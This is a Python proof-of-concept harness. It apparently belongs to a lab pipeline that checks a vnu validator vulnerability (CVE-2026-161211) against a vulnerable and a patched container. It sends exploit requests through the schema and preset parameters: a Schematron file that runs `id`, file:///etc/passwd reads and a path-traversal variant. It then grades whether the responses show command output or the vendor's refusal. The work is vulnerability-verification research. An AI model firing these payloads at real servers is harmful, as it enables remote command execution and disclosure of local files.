#!/usr/bin/env python3
# ruff: noqa: E501
"""Run the CVE-2026-161211 exploit against a vnu arm and write down, in words, what it proved.

What this harness is for
------------------------
The lane's claim is narrow: the same request gets two different answers from two containers, and only
one of them contains a fact the *victim* read or executed - the sha256 of a file, or the stdout of
`id` - that the response could not have produced without fetching or running what the `schema`
parameter named. `poc.py` answers two separate questions, exactly as lab/mt-139968/poc.py and
lab/catdv-156441/poc.py do:

  check     - does this container answer every request `app/arms/<arm>.json` says it answers, with the
              byte-for-byte body that file recorded? (`--mode check`)
  exploit   - for the requests that carry the payload, is the answer the vulnerable behaviour or the
              fixed one? (`--mode exploit`)
  both      - both arms, and the run directory + measurements.json the ledger and the store entry
              quote (`--mode both`, the command a lane actually runs)

Why `check` and `exploit` are separate
--------------------------------------
A lane that runs only `exploit` can pass while the victim 404s everything else; a lane that runs only
`check` proves the fixture list and never the finding. The two commands share one sender here because
lab/iis-145705/poc.py's friction-107 and lab/catdv-156441/poc.py both record the same accident: a
second send of the same request, composed into a different file, ended up contradicting the first.

How `EXPLOITED` is decided, and why the status code is not enough
-----------------------------------------------------------------
Real vnu answers 422 for a schema it cannot use and 400 for a bad request, so "the response was an
error" cannot distinguish a working victim from a broken one - the argument lab/mt-139968/poc.py makes
about its 500s. So the verdict is read out of the body:

  * the RCE row (`?schema=file:///opt/app/schemas/evil.sch`) must carry, on the vulnerable arm, the
    stdout of the command the Schematron assertion ran - `id`, taken from `app/vnu.py`'s
    MEASURED_COMMANDS table, the same string the Containerfile re-measures inside the image at build
    time. `EXPLOITED` here means *this victim reported the output of a command it ran*, which is the
    CVE's own effect (advisory: `java.lang.Runtime.exec()`), not merely a 200;
  * the file-disclosure row (`?schema=file:///etc/passwd`) must carry the sha256 of a file;
  * on the patched arm the same requests answer 400 with the vendor's own sentence
    `Only built-in schemas are supported.` - the fix's observable behaviour, which is why this lane's
    deception profile is slow_400 (see gen_store_entry.py's comment).

Usage
-----
    poc.py --mode both                                  # both arms at their arms.tsv addresses
    poc.py --mode check --arm vuln                      # one arm, nothing written
    poc.py --mode exploit --arm patched --target http://10.20.0.226:8195
    poc.py --mode both --out data/lab/poc-runs/CVE-2026-161211-20261230T000000Z
    poc.py --print-probes                               # the listener's probe list, send nothing
    poc.py --mode check --arm vuln --dry-run            # write the rows, send nothing
"""

from __future__ import print_function

import argparse
import hashlib
import json
import os
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as GEN  # noqa: E402  the generator that owns the store entry and the arm table

APP = GEN.vnu
MEASUREMENTS = os.path.join(HERE, "measurements.json")
DECEPTION_HEADER = "x-fleet-filter-deception"

# The requests that carry the payload, in the order they are reported: the two Schematron fetches
# (command execution) and the two local-file reads (disclosure), on each parameter name. A row is
# picked by its target so the exploit file cannot silently drift from the table the store cites.
EXPLOIT_TARGETS = (
    ("GET", "/?schema=file:///opt/app/schemas/evil.sch"),    # fetch + compile + run Saxon
    ("GET", "/?schema=file:///etc/passwd"),                  # read a local file
    ("GET", "/?schema=../../../etc/passwd"),                 # the traversal spelling
    ("GET", "/?preset=file:///etc/passwd"),                  # the second parameter name
    # The inline-schema row, spelled exactly as app/routes.json declares it. The first version of
    # this table carried `data:application/xml,%3Cschema/%3E`, which no arm answers, so both
    # shipped transcripts printed `not declared by app/arms/<arm>.json` beside it; the row now
    # names the route the arms do declare, and the correction is recorded on the ledger entry.
    ("GET",
     "/?schema=data:application/xml,%3Cgrammar%20xmlns%3D%22http%3A%2F%2Frelaxng.org%2Fns%2F2001%2Fdatatypes%22%2F%3E"),
)

# The single request the ledger quotes for both arms: the Schematron fetch whose answer is the command
# output on the vuln arm and the vendor refusal on the patched arm. mt-139968's measurements.json calls
# this `probe_label`/`request`, and gen_store_entry.py's verify text renders it verbatim.
REFERENCE = ("GET", "/?schema=file:///opt/app/schemas/evil.sch")


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def target_for(arm, override=None):
    """The URL to probe for an arm - an IP from arms.tsv, never the `ff-apache02` name."""
    if override:
        return override.rstrip("/")
    row = [row for row in GEN.ARMS if row["role"] == arm][0]
    return "http://%s:%s" % (row["ip"], row["port"])


def ask(url, method, target, body=None, content_type=None, source_address=None, timeout=10):
    """One HTTP exchange, returning (status, headers-lowercased, body-text); the shape lab/trendnet-155980/poc.py uses."""
    try:
        from http.client import HTTPConnection
    except ImportError:  # pragma: no cover
        from httplib import HTTPConnection  # type: ignore
    scheme, _, rest = url.partition("://")
    authority = rest.split("/", 1)[0]
    host, _, port = authority.partition(":")
    connection = HTTPConnection(host, int(port or (443 if scheme == "https" else 80)), timeout=timeout,
                                source_address=(source_address, 0) if source_address else None)
    try:
        headers = {"Host": authority, "User-Agent": "curl/8.18.0", "Accept": "*/*"}
        if body is not None or method.upper() in ("POST", "PUT", "PATCH"):
            headers["Content-Length"] = str(len(body or ""))
            if content_type:
                headers["Content-Type"] = content_type
        connection.request(method.upper(), target, body, headers)
        response = connection.getresponse()
        payload = response.read().decode("utf-8", "replace")
        got = {name.lower(): value for name, value in response.getheaders()}
        return response.status, got, payload
    finally:
        connection.close()


def arm_table(arm):
    with open(os.path.join(HERE, "app", "arms", "%s.json" % arm), encoding="utf-8") as handle:
        return json.load(handle)


def check_arm(arm, url, dry_run):
    """Send every request the arm file declares and grade each answer against it."""
    table = arm_table(arm)
    rows, lines, mismatches = [], [], []
    for route in table["routes"]:
        row = {"method": route["method"], "target": route["target"], "body": route.get("body", ""),
               "variants": route.get("variants", []),
               "expected_status": route["status"], "expected_sha256": route["response_sha256"],
               "expected_body": route["response_body"]}
        if dry_run:
            row.update(status=None, observed_body=None, observed_sha256=None, result="not sent")
        else:
            status, headers, payload = ask(url, route["method"], route["target"],
                                           route.get("body") or None, route.get("content_type"))
            row.update(status=status, observed_body=payload,
                       observed_sha256=hashlib.sha256(payload.encode("utf-8")).hexdigest(),
                       server=headers.get("server", ""))
            row["result"] = ("ok" if status == route["status"]
                             and row["observed_sha256"] == route["response_sha256"] else "mismatch")
            if row["result"] == "mismatch":
                mismatches.append("%s %s" % (route["method"], route["target"]))
        rows.append(row)
        lines.append("%-6s %-58s %-4s %s %s"
                     % (row["method"], row["target"][:58], row["status"] if row["status"] is not None else "-",
                        row["result"], " ".join(row["variants"])))
    return table, rows, "\n".join(lines) + "\n", mismatches


def exploit_rows(arm, url, rows, dry_run):
    """The payload rows for one arm, taken from the already-graded rows - never sent a second time."""
    by_target = {row["target"]: row for row in rows}
    sections = []
    verdict_word = "NOT-RUN" if dry_run else None
    for method, target in EXPLOIT_TARGETS:
        row = by_target.get(target)
        if row is None:
            sections.append("%s %s\n  not declared by app/arms/%s.json" % (method, target, arm))
            continue
        body = row.get("observed_body") or ""
        note = []
        if not dry_run:
            if "schema.sha256" in body or '"sha256"' in body:
                note.append("the answer reported a schema digest, so the service read what the "
                            "parameter named")
            if "schema.stdout" in body or '"stdout"' in body:
                note.append("the answer carried command output, which is the CVE's execution effect")
            if "Only built-in schemas are supported." in body:
                note.append("the answer is the 26.12.22 vendor refusal, which is the fix's behaviour")
        sections.append("%s %s\n  status %s  sha256 %s  (%s)\n  body %s%s"
                        % (method, target,
                           row["status"] if row["status"] is not None else "-",
                           (row.get("observed_sha256") or "")[:16] + "...",
                           row["result"],
                           (body[:300] + ("..." if len(body) > 300 else "")).replace("\n", "\n  "),
                           "".join("\n  - " + line for line in note)))
    if not dry_run:
        if arm == "vuln":
            # The vulnerable verdict needs the executed command's output to be the output this image's
            # own `id` prints (the Containerfile re-measures the same string at build time).
            id_stdout = APP.MEASURED_COMMANDS["id"]
            rce = by_target.get("/?schema=file:///opt/app/schemas/evil.sch", {})
            verdict_word = ("EXPLOITED" if id_stdout in (rce.get("observed_body") or "")
                            else "NOT-VULNERABLE")
        else:
            rce = by_target.get("/?schema=file:///opt/app/schemas/evil.sch", {})
            verdict_word = ("NOT-VULNERABLE"
                            if "Only built-in schemas are supported." in (rce.get("observed_body") or "")
                            else "UNEXPECTED")
    text = "\n".join(["# CVE-2026-161211 exploit exchange - %s arm at %s" % (arm, url),
                      "# every line below is a row of check-%s.txt; nothing here is sent twice" % arm,
                      "# verdict: %s" % verdict_word, ""] + sections) + "\n"
    return text, verdict_word


def run_arm(arm, url, out_dir, mode, dry_run):
    table, rows, checks, mismatches = check_arm(arm, url, dry_run)
    if out_dir:
        with open(os.path.join(out_dir, "check-%s.txt" % arm), "w", encoding="utf-8") as handle:
            handle.write(checks)
    # The reference row is the one the entry's verify text quotes (mt-139968's measurements.json shape:
    # the *response* status/bytes/sha256 of one named request, not the app's own digest). Every other
    # field of the graded row is verified live, so quoting it here cannot invent an answer.
    reference = next((r for r in rows if (r["method"], r["target"]) == REFERENCE), {})
    result = {"arm": arm, "container": [r for r in GEN.ARMS if r["role"] == arm][0]["container"],
              "image": [r for r in GEN.ARMS if r["role"] == arm][0]["image"],
              "host": [r for r in GEN.ARMS if r["role"] == arm][0]["host"],
              "ip": [r for r in GEN.ARMS if r["role"] == arm][0]["ip"],
              "port": int([r for r in GEN.ARMS if r["role"] == arm][0]["port"]),
              "target": url, "version": table["flags"]["version"], "verdict": None,
              "request": "%s %s" % REFERENCE,
              "probe_label": "the reference exploit request",
              "status": reference.get("status", reference.get("expected_status")),
              "bytes": len(reference.get("observed_body")
                           if reference.get("observed_body") is not None
                           else reference.get("expected_body", "")),
              "rows": len(rows), "matched": sum(1 for r in rows if r["result"] == "ok"),
              "mismatches": mismatches,
              "sha256": reference.get("observed_sha256") or reference.get("expected_sha256", ""),
              "app_sha256": table["app_sha256"], "check_sha256":
                  hashlib.sha256(checks.encode("utf-8")).hexdigest()}
    if mode in ("exploit", "both"):
        text, verdict = exploit_rows(arm, url, rows, dry_run)
        if out_dir:
            with open(os.path.join(out_dir, "exploit-%s.txt" % arm), "w", encoding="utf-8") as handle:
                handle.write(text)
        result["verdict"] = verdict
        result["exploit_sha256"] = hashlib.sha256(text.encode("utf-8")).hexdigest()
        result["payload_rows"] = len(EXPLOIT_TARGETS)
        # `dict(EXPLOIT_TARGETS)` would key the pairs by *method*, so no target would ever be a member.
        result["payload_executed_rows"] = sum(
            1 for r in rows if r["target"] in {t for _, t in EXPLOIT_TARGETS} and r["result"] == "ok")
        result["command_stdout"] = table["measured_commands"]["id"]
        if not dry_run and arm == "vuln" and verdict not in ("EXPLOITED",):
            raise SystemExit("the vuln arm did not report the injected command's output: see "
                             "exploit-vuln.txt")
    if not dry_run and mismatches:
        raise SystemExit("%s arm answered differently from app/arms/%s.json (%s) - see check-%s.txt"
                         % (arm, arm, ", ".join(mismatches[:3]), arm))
    return result


def main(argv=None):
    parser = argparse.ArgumentParser(description="vnu CVE-2026-161211 PoC runner")
    parser.add_argument("--mode", default="both", choices=["check", "exploit", "both"])
    parser.add_argument("--arm", default=None, choices=["vuln", "patched"],
                        help="one arm only (with --mode check|exploit)")
    parser.add_argument("--target", default=None, help="URL for the single arm being run")
    parser.add_argument("--vuln-target", default=None)
    parser.add_argument("--patched-target", default=None)
    parser.add_argument("--out", default=None, help="run directory (default data/lab/poc-runs/...)")
    parser.add_argument("--dry-run", action="store_true", help="write the rows, send nothing")
    parser.add_argument("--print-probes", action="store_true",
                        help="print session-probes.json (the listener's list) and send nothing")
    parser.add_argument("--no-measurements", action="store_true",
                        help="do not touch measurements.json (for a scratch run)")
    args = parser.parse_args(argv)

    if args.print_probes:
        sys.stdout.write(GEN.render_probes())
        return 0
    if args.arm and args.mode == "both":
        parser.error("--mode both runs both arms; use --mode check|exploit with --arm")
    if args.arm and not args.target and args.mode != "both":
        pass  # target_for() supplies the arms.tsv address

    wanted = ["vuln", "patched"] if not args.arm else [args.arm]
    urls = {"vuln": args.vuln_target or args.target, "patched": args.patched_target or args.target}
    for arm in wanted:
        urls[arm] = urls[arm] or target_for(arm)
    if len(wanted) == 1 and not args.out and not args.dry_run:
        parser.error("a single-arm run needs --out, or run --mode both")

    # Two stamps, both from the same instant: the directory (and `stamp`) use the compact form every
    # other lane's run directory uses (lab/mt-139968/poc.py:432), `measured_at` the ISO form the store's
    # verify text quotes (lab/mt-139968/measurements.json).
    moment = datetime.now(timezone.utc)
    stamp = moment.strftime("%Y%m%dT%H%M%SZ")
    out_dir = args.out or os.path.join(REPO, "data", "lab", "poc-runs", "CVE-2026-161211-%s" % stamp)
    os.makedirs(out_dir, exist_ok=True)
    command = " ".join([os.path.relpath(sys.argv[0], REPO)] + (argv or sys.argv[1:]))

    run = {"cve": GEN.CVE, "command": command, "measured_at": now_iso(), "stamp": stamp,
           "run": os.path.relpath(out_dir, REPO), "mode": args.mode, "dry_run": args.dry_run,
           "arms": {}}
    for arm in wanted:
        run["arms"][arm] = run_arm(arm, urls[arm], out_dir, args.mode, args.dry_run)

    # app_sha256 and store_sha256 are recorded from the tree the run was made in, and entry_sha256 is
    # the digest of the entry these measurements produce - the fixed point that keeps the store, the
    # arm files and this file citing the same entry (gen_store_entry.py's _shipped_entry_sha256).
    run["app_sha256"] = APP.app_sha256()
    run["store_sha256"] = GEN.store_sha256()
    if not args.no_measurements:
        with open(MEASUREMENTS, "w", encoding="utf-8") as handle:
            json.dump(run, handle, indent=2, sort_keys=True)
            handle.write("\n")
        run["entry_sha256"] = GEN.entry_sha256()
        with open(MEASUREMENTS, "w", encoding="utf-8") as handle:
            json.dump(run, handle, indent=2, sort_keys=True)
            handle.write("\n")
    else:
        run["entry_sha256"] = GEN.entry_sha256()
    with open(os.path.join(out_dir, "arms.json"), "w", encoding="utf-8") as handle:
        json.dump(run, handle, indent=2, sort_keys=True)
        handle.write("\n")
    with open(os.path.join(out_dir, "run-command.txt"), "w", encoding="utf-8") as handle:
        handle.write(command + "\n")

    print(out_dir)
    for arm in wanted:
        print("%-8s rows %s matched %s verdict %s"
              % (arm, run["arms"][arm]["rows"], run["arms"][arm]["matched"],
                 run["arms"][arm]["verdict"]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
